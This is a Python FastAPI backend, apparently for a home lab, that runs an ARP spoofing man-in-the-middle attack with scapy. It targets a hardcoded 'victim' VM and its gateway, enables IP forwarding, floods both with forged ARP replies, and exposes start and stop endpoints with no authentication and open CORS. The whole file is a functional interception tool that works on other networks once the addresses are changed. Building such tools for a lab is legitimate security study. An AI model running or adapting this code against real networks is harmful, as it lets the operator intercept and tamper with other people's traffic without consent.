from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware
from scapy.all import ARP, Ether, srp, send
import threading
import time
import subprocess

# --- Network configuration ---
VICTIM_IP  = "192.168.222.129"  # Ubuntu-Victim IP
GATEWAY_IP = "192.168.222.2"    # VMware NAT gateway
INTERFACE  = "eth0"             # Kali network interface

app = FastAPI()

app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# Global state
attack_running = False
logs = []

def log(msg):
    logs.append(msg)
    if len(logs) > 50:
        logs.pop(0)
    print(msg)

def get_mac(ip):
    """Returns the MAC address of a given IP using ARP"""
    reply = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                timeout=3, verbose=False, iface=INTERFACE)[0]
    return reply[0][1].hwsrc if reply else None

def spoof(target_ip, spoof_ip):
    """Sends a fake ARP packet: tells target_ip that we are spoof_ip"""
    mac = get_mac(target_ip)
    if mac:
        send(ARP(op=2, pdst=target_ip, hwdst=mac, psrc=spoof_ip),
             verbose=False, iface=INTERFACE)

def restore(dest_ip, src_ip):
    """Restores the real ARP tables after the attack stops"""
    dest_mac = get_mac(dest_ip)
    src_mac  = get_mac(src_ip)
    if dest_mac and src_mac:
        send(ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=src_ip, hwsrc=src_mac),
             count=5, verbose=False, iface=INTERFACE)

def attack_loop():
    global attack_running

    log("[INFO] Starting ARP Spoofing attack...")
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], capture_output=True)

    victim_mac = get_mac(VICTIM_IP)
    if not victim_mac:
        log(f"[ERR] Could not reach victim at {VICTIM_IP}. Is the VM running?")
        attack_running = False
        return

    log(f"[WARN] Victim found: {VICTIM_IP} ({victim_mac})")
    log("[MITM] Injecting fake ARP packets...")

    count = 0
    while attack_running:
        spoof(VICTIM_IP, GATEWAY_IP)
        spoof(GATEWAY_IP, VICTIM_IP)
        count += 2
        if count % 10 == 0:
            log(f"[MITM] {count} packets sent — traffic intercepted")
        time.sleep(2)

    log("[INFO] Restoring ARP tables...")
    restore(VICTIM_IP, GATEWAY_IP)
    restore(GATEWAY_IP, VICTIM_IP)
    subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=0"], capture_output=True)
    log("[INFO] Attack stopped. Network restored.")


# --- API Endpoints ---

@app.get("/")
def root():
    return {"status": "NetOrchestra backend is running"}

@app.post("/api/ataque/start")
def start():
    global attack_running, logs
    if attack_running:
        return {"status": "Attack already running", "code": 400}
    logs = []
    attack_running = True
    threading.Thread(target=attack_loop, daemon=True).start()
    return {"status": "Attack started", "code": 200}

@app.post("/api/ataque/stop")
def stop():
    global attack_running
    attack_running = False
    return {"status": "Attack stopped", "code": 200}

@app.get("/api/logs")
def get_logs():
    return {"logs": logs.copy()}
